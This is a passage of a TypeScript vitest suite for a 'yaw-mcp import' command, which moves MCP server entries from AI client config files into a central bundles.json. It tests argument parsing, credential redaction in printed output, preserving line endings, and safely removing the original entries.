import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { basename, dirname, join } from "node:path";
import { PassThrough, Writable } from "node:stream";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import type { EntryTransform } from "../client-config.js";
import { IMPORT_USAGE, parseImportArgs, runImport } from "../import-cmd.js";
import { CURRENT_OS, INSTALL_TARGETS, resolveInstallPath } from "../install-targets.js";
import { loadLocalBundles } from "../local-bundles.js";
import { CONFIG_DIRNAME } from "../paths.js";

let synthHome: string;
let synthCwd: string;

beforeEach(() => {
  synthHome = mkdtempSync(join(tmpdir(), "yaw-import-"));
  synthCwd = mkdtempSync(join(synthHome, "cwd-"));
});

afterEach(() => {
  rmSync(synthHome, { recursive: true, force: true });
});

function capture() {
  const out: string[] = [];
  const err: string[] = [];
  return {
    out: (s: string) => out.push(s),
    err: (s: string) => err.push(s),
    text: () => out.join(""),
    errText: () => err.join(""),
  };
}

/** Claude Code's user-scope file: `~/.claude.json`, `mcpServers` at the root. */
function writeClaudeCode(content: unknown): string {
  const path = join(synthHome, ".claude.json");
  writeFileSync(path, JSON.stringify(content, null, 2));
  return path;
}

/** VS Code's WORKSPACE file: `<project>/.vscode/mcp.json`, whose top-level key
 *  is `servers`, not `mcpServers`. Pasting a Claude Code shape here fails
 *  silently, which is exactly why the importer reads the shape off
 *  INSTALL_TARGETS instead of assuming one. */
function writeVsCodeWorkspace(content: unknown): string {
  mkdirSync(join(synthCwd, ".vscode"), { recursive: true });
  const path = join(synthCwd, ".vscode", "mcp.json");
  writeFileSync(path, JSON.stringify(content, null, 2));
  return path;
}

function bundles(): Array<Record<string, unknown>> {
  const path = join(synthHome, CONFIG_DIRNAME, "bundles.json");
  return (JSON.parse(readFileSync(path, "utf8")) as { servers: Array<Record<string, unknown>> }).servers;
}

/** Seed ~/.yaw-mcp/bundles.json with servers the import will then meet. These
 *  are SLUG-LESS on purpose -- an entry carrying a catalog slug refuses a
 *  cross-slug merge outright, and the case worth covering is the one that
 *  MERGES (an app-written or previously-imported entry), where the replacement
 *  is silent unless this command reports it. */
function writeBundles(servers: Array<Record<string, unknown>>): string {
  const dir = join(synthHome, CONFIG_DIRNAME);
  mkdirSync(dir, { recursive: true });
  const path = join(dir, "bundles.json");
  writeFileSync(path, `${JSON.stringify({ version: 1, servers }, null, 2)}\n`);
  return path;
}

/** A client config with yaw-mcp already wired in (what `yaw-mcp install`
 *  writes) plus two servers of the user's own. The broker entry is what makes
 *  removing the originals safe -- without it the servers would be reachable
 *  from nowhere at all. */
const WIRED = {
  mcpServers: {
    mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] },
    github: { command: "npx", args: ["-y", "@modelcontextprotocol/server-github"], env: { GITHUB_TOKEN: "ghp_x" } },
    linear: { url: "https://mcp.linear.app/mcp", headers: { Authorization: "Bearer lin_x" } },
  },
};

describe("parseImportArgs", () => {
  it("requires a client", () => {
    expect(parseImportArgs([]).ok).toBe(false);
  });

  it("rejects a client that is not in the install target table", () => {
    const r = parseImportArgs(["emacs"]);
    expect(r.ok).toBe(false);
    if (!r.ok) expect(r.error).toContain("emacs");
  });

  it("parses a client plus the scope flags", () => {
    const r = parseImportArgs(["vscode", "--scope", "project", "--project-dir", "/tmp/p"]);
    expect(r.ok).toBe(true);
    if (r.ok) {
      expect(r.options.clientId).toBe("vscode");
      expect(r.options.scope).toBe("project");
      expect(r.options.projectDir).toBe("/tmp/p");
    }
  });

  it("refuses --remove-originals together with --keep-originals", () => {
    // They are opposite answers to one question, and picking a winner silently
    // is exactly the class of thing this command must not do to a file the
    // user did not ask it to touch.
    const r = parseImportArgs(["claude-code", "--remove-originals", "--keep-originals"]);
    expect(r.ok).toBe(false);
    if (!r.ok) expect(r.error).toMatch(/--remove-originals|--keep-originals/);
  });

  it("parses --force, install's word for overwriting a differing entry", () => {
    const r = parseImportArgs(["claude-code", "--force"]);
    expect(r.ok).toBe(true);
    if (r.ok) expect(r.options.force).toBe(true);
    const plain = parseImportArgs(["claude-code"]);
    expect(plain.ok && plain.options.force).toBeFalsy();
  });

  it("flags --help as a help result carrying the usage", () => {
    // The stdout routing and exit 0 happen in index.ts's dispatcher, which
    // this never reaches; what the parser owns is the flag and the text.
    const r = parseImportArgs(["--help"]);
    expect(r.ok).toBe(false);
    if (!r.ok) {
      expect(r.help).toBe(true);
      expect(r.error).toBe(IMPORT_USAGE);
    }
  });

  it("refuses --scope outside user|project|local, and --scope with no value", () => {
    // import's OWN --scope switch, not parseSiteFlag's: dropping the
    // allow-list down to a presence check would let "global" through and
    // resolve a scope no client reads, and the run would report success
    // against a file nothing loads.
    for (const argv of [
      ["claude-code", "--scope", "global"],
      ["claude-code", "--scope"],
    ]) {
      const r = parseImportArgs(argv);
      expect(r.ok).toBe(false);
      if (!r.ok) expect(r.error).toBe(`yaw-mcp import: --scope requires user|project|local\n${IMPORT_USAGE}`);
    }
  });

  it("refuses --project-dir with no value, and with a flag-like token", () => {
    // `--project-dir --dry-run` is what an unset shell variable produces.
    // Taking "--dry-run" as the directory would resolve the scope under a path
    // literally named --dry-run and swallow the flag, so the run would look
    // like it worked while reading a config nobody has.
    for (const argv of [
      ["claude-code", "--project-dir"],
      ["claude-code", "--project-dir", "--dry-run"],
    ]) {
      const r = parseImportArgs(argv);
      expect(r.ok).toBe(false);
      if (!r.ok) expect(r.error).toBe(`yaw-mcp import: --project-dir requires a value\n${IMPORT_USAGE}`);
    }
  });

  it("refuses an unknown flag instead of reading it as a client name", () => {
    // Without the `-` branch a typo'd flag falls through to the positional
    // list, and the run answers "unknown client \"--bogus\"" -- sending the
    // user to the client list for what is a flag problem.
    const r = parseImportArgs(["claude-code", "--bogus"]);
    expect(r.ok).toBe(false);
    if (!r.ok) expect(r.error).toBe(`yaw-mcp import: unknown flag "--bogus"\n${IMPORT_USAGE}`);
  });
});

describe("runImport -- a client yaw-mcp cannot configure on this OS", () => {
  it("refuses Claude Desktop on Linux with the undocumented-path reason and an import-shaped remedy", async () => {
    const cap = capture();
    const r = await runImport({ clientId: "claude-desktop", os: "linux", home: synthHome, cwd: synthCwd, ...cap });
    expect(r.exitCode).toBe(2);
    expect(r.written).toEqual([]);
    expect(cap.errText()).toBe(
      "yaw-mcp import: Claude Desktop on linux is not supported yet.\n" +
        "  Claude Desktop for Linux is in beta, and Anthropic has not documented where it reads claude_desktop_config.json.\n" +
        '  Add those servers to yaw-mcp yourself instead: `yaw-mcp add <slug>` for a catalog server, or `yaw-mcp add <name> --command "<launch line>"` for any other.\n',
    );
    expect(cap.text()).toBe("");
  });

  it("does not advertise --os, a flag import does not have, for a client with no build on this OS", async () => {
    // No real client is missing an OS without a reason today, so cursor is
    // made to be one for the length of this test and then put back.
    const cursor = INSTALL_TARGETS.find((t) => t.clientId === "cursor");
    if (!cursor) throw new Error("INSTALL_TARGETS lost cursor");
    const saved = cursor.availableOn;
    cursor.availableOn = ["macos", "windows"];
    try {
      const cap = capture();
      const r = await runImport({ clientId: "cursor", os: "linux", home: synthHome, cwd: synthCwd, ...cap });
      expect(r.exitCode).toBe(2);
      expect(cap.errText()).toBe("yaw-mcp import: Cursor is not available on linux.\n  Pick a different client.\n");
    } finally {
      cursor.availableOn = saved;
    }
  });
});

describe("runImport -- reading a client config", () => {
  it("imports the servers a Claude Code config already has", async () => {
    writeClaudeCode(WIRED);
    const cap = capture();
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      keepOriginals: true,
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    const rows = bundles();
    expect(rows.map((s) => s.namespace).sort()).toEqual(["github", "linear"]);
    const gh = rows.find((s) => s.namespace === "github");
    expect(gh?.command).toBe("npx");
    expect(gh?.args).toEqual(["-y", "@modelcontextprotocol/server-github"]);
    // The entry's NAME is the key the user's client shows, which is the only
    // identity an imported server has -- there is no catalog slug.
    expect(gh?.name).toBe("github");
    expect(gh?.slug).toBeUndefined();
  });

  it("never imports yaw-mcp's own entry, under any of its names", async () => {
    // Importing the broker into itself makes yaw-mcp spawn yaw-mcp on every
    // activation. The current key is `mcp`; the three legacy ones are still on
    // disk in upgraded installs, and `try` writes `yaw-mcp-try-<slug>`.
    writeClaudeCode({
      mcpServers: {
        mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] },
        "mcp.hosting": { command: "npx", args: ["-y", "mcp.hosting"] },
        mcph: { command: "npx", args: ["-y", "mcph"] },
        "yaw-mcp": { command: "npx", args: ["-y", "@yawlabs/mcp"] },
        "yaw-mcp-try-brave": { command: "npx", args: ["-y", "brave"] },
        github: { command: "npx", args: ["-y", "gh"] },
      },
    });
    await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, keepOriginals: true, ...capture() });
    expect(bundles().map((s) => s.namespace)).toEqual(["github"]);
  });

  it("reads VS Code's `servers` key, not `mcpServers`", async () => {
    // VS Code is the one client in the table whose top-level key differs. The
    // shape comes off INSTALL_TARGETS, so this is the case that proves the
    // importer is not assuming a single spelling.
    writeVsCodeWorkspace({ servers: { fetch: { command: "uvx", args: ["mcp-server-fetch"] } } });
    const cap = capture();
    const r = await runImport({
      clientId: "vscode",
      scope: "project",
      projectDir: synthCwd,
      home: synthHome,
      cwd: synthCwd,
      keepOriginals: true,
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    expect(bundles().map((s) => s.namespace)).toEqual(["fetch"]);
  });

  it("carries a remote entry across as a remote entry", async () => {
    writeClaudeCode(WIRED);
    await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, keepOriginals: true, ...capture() });
    const linear = bundles().find((s) => s.namespace === "linear");
    expect(linear?.type).toBe("remote");
    expect(linear?.url).toBe("https://mcp.linear.app/mcp");
    expect(linear?.headers).toEqual({ Authorization: "Bearer lin_x" });
    expect(linear?.command).toBeUndefined();
  });

  it("carries env across, and reports the KEY names without their values", async () => {
    // The env is what makes an imported server actually work, so dropping it
    // would import a server that cannot start. It is also where the
    // credentials are, so the transcript names the keys and points at the
    // vault -- and never prints a value.
    writeClaudeCode(WIRED);
    const cap = capture();
    await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, keepOriginals: true, ...cap });
    expect(bundles().find((s) => s.namespace === "github")?.env).toEqual({ GITHUB_TOKEN: "ghp_x" });
    const all = cap.text() + cap.errText();
    expect(all).toContain("GITHUB_TOKEN");
    expect(all).not.toContain("ghp_x");
    expect(all).not.toContain("lin_x");
    // env keys get the one-step `set env.KEY --secret`, and a remote server's
    // header the same step under its own key.
    expect(all).toContain(
      "plain values: GITHUB_TOKEN. Move each one into the vault with `yaw-mcp set <server> env.KEY --secret`",
    );
    expect(all).toContain(
      "Header credentials came across as plain values: Authorization. Move each one into the vault with `yaw-mcp set <server> headers.NAME --secret`",
    );
  });

  it("derives a namespace and reports a collision rather than silently keeping one", async () => {
    // Two client keys can derive one namespace ("my-tool" and "My Tool" both
    // land on "mytool"). The second overwrites the first through the upsert,
    // so the user has to be told which key won.
    writeClaudeCode({ mcpServers: { "my-tool": { command: "a" }, "My Tool": { command: "b" } } });
    const cap = capture();
    await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, keepOriginals: true, ...cap });
    const all = cap.text() + cap.errText();
    expect(all).toMatch(/collision|collide/i);
    expect(all).toContain("mytool");
  });

  it("says so, and writes nothing, when there is nothing to import", async () => {
    writeClaudeCode({ mcpServers: { mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] } } });
    const cap = capture();
    const r = await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, ...cap });
    expect(r.exitCode).toBe(0);
    expect(cap.text()).toMatch(/Nothing to import: no servers in .* beyond yaw-mcp's own entry\./);
    expect(r.written).toEqual([]);
  });

  it("reports a missing client config as nothing to import, and exits 0", async () => {
    // The same expected state as a config with no server container, which
    // already exited 0: exiting 1 here failed a setup script that imports
    // from every client on the first client the user does not have.
    const cap = capture();
    const r = await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, ...cap });
    expect(r.exitCode).toBe(0);
    expect(r.written).toEqual([]);
    expect(cap.text()).toMatch(/Nothing to import: .*does not exist/);
  });

  it("reports an empty client config as nothing to import, and exits 0", async () => {
    writeFileSync(join(synthHome, ".claude.json"), "");
    const cap = capture();
    const r = await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, ...cap });
    expect(r.exitCode).toBe(0);
    expect(cap.text()).toMatch(/Nothing to import: .*is empty/);
  });

  it("never imports an entry that LAUNCHES yaw-mcp, whatever key it sits under", async () => {
    // `claude mcp add yaw -- npx -y @yawlabs/mcp@latest` wires the broker under
    // a key that is none of its own names. Going by key alone imported it as
    // a server of itself.
    writeClaudeCode({
      mcpServers: {
        yaw: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] },
        wrapped: { command: "cmd", args: ["/c", "npx", "-y", "@yawlabs/mcp"] },
        bin: { command: "yaw-mcp" },
        shim: { command: "cmd.exe", args: ["/c", "C:\\Users\\me\\AppData\\Roaming\\npm\\yaw-mcp.cmd"] },
        // cmd's own switches ahead of /c, in any case.
        switches: { command: "CMD", args: ["/D", "/s", "/C", "yaw-mcp"] },
        hosted: { command: "/opt/oam", args: ["--no-check", "/usr/lib/node_modules/@yawlabs/mcp/dist/index.js"] },
        // A different package of the same scope, and a server that merely has
        // the bin's name as an ordinary argument: both are real servers.
        compliance: { command: "npx", args: ["-y", "@yawlabs/mcp-compliance"] },
        notes: { command: "node", args: ["notes.js", "yaw-mcp"] },
        // Under `cmd /c`, only the program cmd runs is the broker question: a
        // directory or a container named yaw-mcp later in the line is that
        // program's argument.
        fs: {
          command: "cmd",
          args: ["/c", "npx", "-y", "@modelcontextprotocol/server-filesystem", "C:\\src\\yaw-mcp"],
        },
        box: { command: "cmd", args: ["/c", "docker", "run", "-i", "--rm", "--name", "yaw-mcp", "img"] },
      },
    });
    const cap = capture();
    await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, keepOriginals: true, ...cap });
    expect(
      bundles()
        .map((s) => s.namespace)
        .sort(),
    ).toEqual(["box", "compliance", "fs", "notes"]);
    expect(cap.text()).toMatch(/Skipped yaw-mcp's own entries: yaw, wrapped, bin, shim, switches, hosted\n/);
  });

  it("never prints a credential from a stored git url or a dropped client url", async () => {
    // The stored git url is hand-editable, so it can carry a token in its
    // userinfo; the "was" line and the launch-change note both render it. The
    // url an entry with a command loses is printed in its ignoring-note.
    writeBundles([
      {
        id: "local-srv",
        name: "srv",
        namespace: "srv",
        type: "local",
        transport: "stdio",
        git: { url: "https://user:ghp_tok123secret@github.com/acme/srv.git", commit: "a".repeat(40) },
        isActive: true,
      },
    ]);
    writeClaudeCode({
      mcpServers: {
        srv: { command: "node", args: ["s.js"] },
        both: { command: "node", args: ["b.js"], url: "https://u:pw_secret99@mcp.example.com/mcp?key=AIzaKey123" },
      },
    });
    const cap = capture();
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      keepOriginals: true,
      force: true,
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    const all = cap.text() + cap.errText();
    expect(all).toContain("was: git https://***@github.com/acme/srv.git");
    expect(all).toContain("from: git https://***@github.com/acme/srv.git");
    expect(all).toContain("ignoring 'url' on \"both\"");
    expect(all).not.toContain("ghp_tok123secret");
    expect(all).not.toContain("pw_secret99");
    expect(all).not.toContain("AIzaKey123");
  });

  it("prints a stored git url's bare username as stored, as add and list --json do", async () => {
    // `ssh://git@host/...` is the address, not a credential: the "was" line
    // must show the url bundles.json holds, the same as `add`'s renderer.
    writeBundles([
      {
        id: "local-srv",
        name: "srv",
        namespace: "srv",
        type: "local",
        transport: "stdio",
        git: { url: "ssh://git@github.com/acme/srv.git", commit: "a".repeat(40) },
        isActive: true,
      },
    ]);
    writeClaudeCode({ mcpServers: { srv: { command: "node", args: ["s.js"] } } });
    const cap = capture();
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      keepOriginals: true,
      force: true,
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    const all = cap.text() + cap.errText();
    expect(all).toContain("was: git ssh://git@github.com/acme/srv.git");
    expect(all).not.toContain("ssh://***@");
  });

  it("warns, naming the span and never the value around it, when a ${...} is carried across as text", async () => {
    // Windsurf's row declares no `hooks.importVariables`, so its entries are
    // not interpreted, and yaw-mcp fills in only ${secret:NAME} at launch:
    // the entry lands as written, and the run says which spans it carried so
    // the original is not removed on trust. (Claude Code, which this case
    // used to run against, now declares "posix-env" and refuses by name --
    // import-cmd-client-vars.test.ts.)
    const windsurf = resolveInstallPath({
      clientId: "windsurf",
      scope: "user",
      os: CURRENT_OS,
      home: synthHome,
    }).absolute;
    mkdirSync(dirname(windsurf), { recursive: true });
    writeFileSync(
      windsurf,
      JSON.stringify({
        mcpServers: {
          api: {
            command: "npx",
            args: ["-y", "srv", "--root=${HOME}/data"],
            env: { API_KEY: "prefix-${API_KEY}", VAULTED: "${secret:TOKEN}" },
          },
          plain: { command: "npx", args: ["-y", "plain"] },
        },
      }),
    );
    const cap = capture();
    const r = await runImport({ clientId: "windsurf", home: synthHome, cwd: synthCwd, keepOriginals: true, ...cap });
    expect(r.exitCode).toBe(0);
    // Carried verbatim -- the import itself is unchanged.
    expect(bundles().find((s) => s.namespace === "api")?.env).toEqual({
      API_KEY: "prefix-${API_KEY}",
      VAULTED: "${secret:TOKEN}",
    });
    const warning = cap
      .errText()
      .split("\n")
      .filter((l) => l.includes("as literal text"));
    expect(warning.length).toBe(1);
    expect(warning[0]).toContain('carrying ${HOME}, ${API_KEY} on "api"');
    expect(warning[0]).toContain("if Windsurf expands those itself");
    // yaw-mcp's own reference is resolved at spawn and is not a carried span;
    // the text a span sat in is never printed.
    expect(warning[0]).not.toContain("${secret:TOKEN}");
    expect(warning[0]).not.toContain("prefix-");
    expect(warning[0]).not.toContain("/data");
  });

  it("refuses to act on a client config that is not valid JSON", async () => {
    writeFileSync(join(synthHome, ".claude.json"), "{ not json");
    const cap = capture();
    const r = await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, ...cap });
    expect(r.exitCode).toBe(1);
    expect(cap.errText()).toMatch(/JSON/);
  });

  it("writes nothing under --dry-run", async () => {
    writeClaudeCode(WIRED);
    const before = readFileSync(join(synthHome, ".claude.json"), "utf8");
    const cap = capture();
    const r = await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, dryRun: true, ...cap });
    expect(r.exitCode).toBe(0);
    expect(r.written).toEqual([]);
    expect(cap.text()).toContain("github");
    // Neither file moved.
    expect(readFileSync(join(synthHome, ".claude.json"), "utf8")).toBe(before);
    const loaded = await loadLocalBundles({ home: synthHome, cwd: synthCwd });
    expect(loaded.config?.servers ?? []).toEqual([]);
  });
});

describe("runImport -- the duplicate-run trap", () => {
  it("warns that the originals keep loading, and asks before removing them", async () => {
    // The trap this command exists to close: after an import the client is
    // still launching the server DIRECTLY as well as through yaw-mcp, so the
    // user is running two copies of every server they imported.
    writeClaudeCode(WIRED);
    const cap = capture();
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      promptAnswer: "n",
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    const all = cap.text() + cap.errText();
    expect(all).toMatch(/twice|both|still/i);
    // Declined: the client config is byte-identical.
    const after = JSON.parse(readFileSync(join(synthHome, ".claude.json"), "utf8"));
    expect(Object.keys(after.mcpServers).sort()).toEqual(["github", "linear", "mcp"]);
  });

  it("removes exactly the imported entries when the user says yes", async () => {
    writeClaudeCode(WIRED);
    const cap = capture();
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      promptAnswer: "y",
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    const after = JSON.parse(readFileSync(join(synthHome, ".claude.json"), "utf8"));
    // The yaw-mcp entry stays -- it is how the imported servers are reached now.
    expect(Object.keys(after.mcpServers)).toEqual(["mcp"]);
    expect(r.written).toContain(join(synthHome, ".claude.json"));
  });

  it("never removes an original without being asked", async () => {
    // Off a TTY with no explicit flag, the import still happens and the
    // originals STAY -- silently unwiring a user's working client config is a
    // worse outcome than running a server twice.
    writeClaudeCode(WIRED);
    const cap = capture();
    const r = await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, isTTY: false, ...cap });
    expect(r.exitCode).toBe(0);
    const after = JSON.parse(readFileSync(join(synthHome, ".claude.json"), "utf8"));
    expect(Object.keys(after.mcpServers).sort()).toEqual(["github", "linear", "mcp"]);
    // ...and it names the flag that would have done it.
    expect(cap.text() + cap.errText()).toContain("--remove-originals");
  });

  it("--remove-originals ends a CRLF config that had no final line break in one CRLF, with no bare LF anywhere", async () => {
    // A ~/.claude.json saved with CRLF and no final line break has nothing at
    // its end for the removal to keep, so the write ADDS one -- and it has to
    // be the file's own line ending. A bare "\n" after a CRLF body leaves the
    // file with mixed line endings: it still parses, but editors flag it and
    // every diff of it is noise.
    const path = join(synthHome, ".claude.json");
    writeFileSync(path, JSON.stringify(WIRED, null, 2).replace(/\n/g, "\r\n"));
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      isTTY: false,
      ...capture(),
    });
    expect(r.exitCode).toBe(0);
    const after = readFileSync(path, "utf8");
    // The whole file: the broker entry alone, every line break a CRLF, and
    // exactly one CRLF after the closing brace.
    expect(after).toBe(
      `${JSON.stringify({ mcpServers: { mcp: WIRED.mcpServers.mcp } }, null, 2).replace(/\n/g, "\r\n")}\r\n`,
    );
    expect(after).not.toMatch(/(?<!\r)\n/);
  });

  it("--remove-originals removes them with no prompt, and ends an LF config that had no final line break in exactly one LF", async () => {
    // The other side of the case above: an LF file gets an LF, not a CRLF,
    // and one of them -- not a CR anywhere, not a doubled line break.
    const path = writeClaudeCode(WIRED);
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      isTTY: false,
      ...capture(),
    });
    expect(r.exitCode).toBe(0);
    expect(readFileSync(path, "utf8")).toBe(
      `${JSON.stringify({ mcpServers: { mcp: WIRED.mcpServers.mcp } }, null, 2)}\n`,
    );
  });

  it("--remove-originals ends a CRLF Codex config.toml that had no final line break in one CRLF", async () => {
    // The same write for Codex CLI, whose config is TOML: a CRLF config.toml
    // with no final line break, the imported table in the middle and the
    // broker's table last. Removing the middle table leaves the text ending
    // on the broker's last line, so the write adds the line break -- a CRLF.
    const dir = join(synthHome, ".codex");
    mkdirSync(dir, { recursive: true });
    const path = join(dir, "config.toml");
    writeFileSync(
      path,
      'model = "o3"\r\n\r\n[mcp_servers.github]\r\ncommand = "npx"\r\nargs = ["-y", "gh"]\r\n\r\n[mcp_servers.mcp]\r\ncommand = "npx"\r\nargs = ["-y", "@yawlabs/mcp@latest"]',
    );
    const r = await runImport({
      clientId: "codex-cli",
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      isTTY: false,
      ...capture(),
    });
    expect(r.exitCode).toBe(0);
    expect(r.written).toContain(path);
    const after = readFileSync(path, "utf8");
    expect(after).toBe(
      'model = "o3"\r\n\r\n[mcp_servers.mcp]\r\ncommand = "npx"\r\nargs = ["-y", "@yawlabs/mcp@latest"]\r\n',
    );
    expect(after).not.toMatch(/(?<!\r)\n/);
  });

  it("REFUSES to remove the originals when the client is not wired to yaw-mcp", async () => {
    // Without a yaw-mcp entry in the client config, removing the originals
    // leaves the client with no way to reach ANY of them -- the import would
    // read as a success and take every server offline.
    writeClaudeCode({ mcpServers: { github: { command: "npx", args: ["-y", "gh"] } } });
    const cap = capture();
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    const after = JSON.parse(readFileSync(join(synthHome, ".claude.json"), "utf8"));
    expect(Object.keys(after.mcpServers)).toEqual(["github"]);
    expect(cap.errText()).toContain("yaw-mcp install claude-code");
  });

  it("leaves every sibling key in the client config alone", async () => {
    // ~/.claude.json holds far more than mcpServers. A removal that rewrote
    // the file wholesale would take the rest of the user's Claude Code state
    // with it.
    writeClaudeCode({
      numStartups: 42,
      projects: { "/some/dir": { allowedTools: ["Bash"] } },
      mcpServers: { mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] }, github: { command: "npx" } },
    });
    await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      ...capture(),
    });
    const after = JSON.parse(readFileSync(join(synthHome, ".claude.json"), "utf8"));
    expect(after.numStartups).toBe(42);
    expect(after.projects["/some/dir"].allowedTools).toEqual(["Bash"]);
    expect(Object.keys(after.mcpServers)).toEqual(["mcp"]);
  });
});

describe("runImport -- --dry-run previews what --remove-originals would take out", () => {
  // The removal is the one step of an import that edits a file the user did
  // not name, and a dry run that was asked for it printed the same preview as
  // a plain --dry-run -- never saying it would take anything out of the
  // client config. It now names the file and each key, through the real
  // run's own search and splice, and prints nothing extra without the flag.

  /** Codex CLI's config.toml as the ship audit had it: CRLF, one server of the
   *  user's own in the middle, the broker's table last. */
  const CODEX_TOML =
    'model = "o3"\r\n\r\n[mcp_servers.fs]\r\ncommand = "npx"\r\nargs = ["-y", "@modelcontextprotocol/server-filesystem", "C:/tmp"]\r\n\r\n[mcp_servers.mcp]\r\ncommand = "npx"\r\nargs = ["-y", "@yawlabs/mcp@latest"]\r\n';

  function writeCodex(): string {
    const dir = join(synthHome, ".codex");
    mkdirSync(dir, { recursive: true });
    const path = join(dir, "config.toml");
    writeFileSync(path, CODEX_TOML);
    return path;
  }

  it("names the file and each key, writes nothing, and the real run then removes exactly that key", async () => {
    const path = writeCodex();
    const cap = capture();
    const r = await runImport({
      clientId: "codex-cli",
      home: synthHome,
      cwd: synthCwd,
      dryRun: true,
      removeOriginals: true,
      isTTY: false,
      ...cap,
    });
    expect(r.exitCode).toBe(0);
    expect(r.written).toEqual([]);
    // The whole tail of the transcript, so the lines are pinned in order and
    // the banner still comes last.
    const tail = `\nSkipped yaw-mcp's own entries: mcp\n\nWould remove 1 entry from ${path} (--remove-originals):\n  fs\n\n--- dry run: nothing was written ---\n`;
    expect(cap.text().slice(-tail.length)).toBe(tail);
    expect(cap.errText()).toBe("");
    // Neither file moved.
    expect(readFileSync(path, "utf8")).toBe(CODEX_TOML);
    const loaded = await loadLocalBundles({ home: synthHome, cwd: synthCwd });
    expect(loaded.config?.servers ?? []).toEqual([]);

    // The preview described the run it previews: the same flags without
    // --dry-run take out that one table and nothing else.
    const real = capture();
    const rr = await runImport({
      clientId: "codex-cli",
      home: synthHome,
      cwd: synthCwd,
      removeOriginals: true,
      isTTY: false,
      ...real,
    });
    expect(rr.exitCode).toBe(0);
    expect(real.text()).toContain(`Removed 1 entry from ${path}.`);
    expect(readFileSync(path, "utf8")).toBe(
      'model = "o3"\r\n\r\n[mcp_servers.mcp]\r\ncommand = "npx"\r\nargs = ["-y", "@yawlabs/mcp@latest"]\r\n',
    );
  });

  it("prints nothing about removing without --remove-originals", async () => {
    // A real run without the flag leaves the file alone or asks first, and a
    // preview cannot answer that question for the user -- so the plain dry
    // run is unchanged.
    const path = writeCodex();
    const cap = capture();
    const r = await runImport({ clientId: "codex-cli", home: synthHome, cwd: synthCwd, dryRun: true, ...cap });
    expect(r.exitCode).toBe(0);
    const tail = "\nSkipped yaw-mcp's own entries: mcp\n\n--- dry run: nothing was written ---\n";
    expect(cap.text().slice(-tail.length)).toBe(tail);
    expect(cap.text()).not.toMatch(/Would remove|--remove-originals/);
    expect(cap.errText()).toBe("");
    expect(readFileSync(path, "utf8")).toBe(CODEX_TOML);
  });

  it("gives the real run's refusal, in the conditional, when the client has no yaw-mcp entry", async () => {
    // Removing the originals with no broker entry leaves the client reaching
    // none of them, so the real run refuses -- and a preview promising the
    // removal would have been the one line in the run that was false.
    writeClaudeCode({ mcpServers: { github: { command: "npx", args: ["-y", "gh"] } } });
    const dry = capture();
    const r = await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      dryRun: true,
      removeOriginals: true,
      ...dry,
    });
    expect(r.exitCode).toBe(0);
    expect(dry.text()).not.toMatch(/Would remove/);
    expect(dry.errText()).toMatch(/^Would not remove the originals: no yaw-mcp entry in /);
    expect(dry.errText()).toContain("Run `yaw-mcp install claude-code` first");
    // One reason in one wording: the real run's line, lead aside.
    const real = capture();
    await runImport({ clientId: "claude-code", home: synthHome, cwd: synthCwd, removeOriginals: true, ...real });
    expect(real.errText()).toMatch(/^Not removing the originals: /);
    expect(dry.errText()).toBe(
      real.errText().replace("Not removing the originals: ", "Would not remove the originals: "),
    );
  });

  it("names only the key that would own the namespace when two keys derive one", async () => {
    // "my-tool" and "My Tool" both derive "mytool"; only the last writer is
    // imported, so the real run leaves "my-tool" in the client config. The
    // preview must not list it as removed.
    const path = writeClaudeCode({
      mcpServers: {
        mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] },
        "my-tool": { command: "a" },
        "My Tool": { command: "b" },
      },
    });
    const cap = capture();
    await runImport({
      clientId: "claude-code",
      home: synthHome,
      cwd: synthCwd,
      dryRun: true,
      removeOriginals: true,
      ...cap,
    });
    expect(cap.text()).toContain(
      `\nWould remove 1 entry from ${path} (--remove-originals):\n  "My Tool"\n\n--- dry run: nothing was written ---\n`,
    );
  });

  it("names a key the splicer refuses as one that would stay, and does not list it as removed", async () => {
    // The dry run runs the real splice over the same bytes, so a key the real
    // run cannot take out (an empty-string key is the shape that reaches the
    // refusal) is reported the way the real run reports it, not promised.
    const path = writeClaudeCode({
      mcpServers: {
        mcp: { command: "npx", args: ["-y", "@yawlabs/mcp@latest"] },
        "": { command: "ghost" },
